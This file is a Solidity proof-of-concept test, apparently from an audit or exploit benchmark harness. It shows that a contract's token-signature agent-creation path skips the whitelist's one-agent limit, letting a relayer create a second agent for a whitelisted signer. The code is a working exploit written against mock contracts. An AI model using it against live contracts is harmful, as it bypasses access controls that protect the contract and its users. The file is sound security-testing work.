// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_96_L08_r1 is ExhibitHarness {
    address constant SIGNER = address(0xA11CE);
    address constant RELAYER = address(0xB0B);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addWhitelistAddress(SIGNER);

        mockToken.mint(SIGNER, 1000e18);
        vm.prank(SIGNER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(RELAYER);
        _setup();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory prop = "base64Proposal";
        string memory url = "serverURL";

        (bytes memory sig1, ) = generateSignature(pid1, prop, url);

        // First legitimate token-based agent creation by the whitelisted signer.
        vm.prank(RELAYER);
        blueprint.createAgentWithTokenWithSig(
            pid1, prop, address(0), url, address(mockToken), sig1
        );

        // The token path did not consume the whitelist one-agent slot.
        assertEq(uint256(blueprint.whitelistUsers(SIGNER)), 1, "whitelist status changed");

        (bytes memory sig2, ) = generateSignature(pid2, prop, url);
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithTokenWithSig.selector,
            pid2,
            prop,
            address(0),
            url,
            address(mockToken),
            sig2
        );

        // Second agent creation should be forbidden for a whitelisted user,
        // but the token-signature path bypasses the whitelist restriction.
        bool ok = _bypass("whitelistedUserSecondAgentViaTokenSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getLatestUserProjectID(SIGNER), pid2, "second agent not created");
    }
}
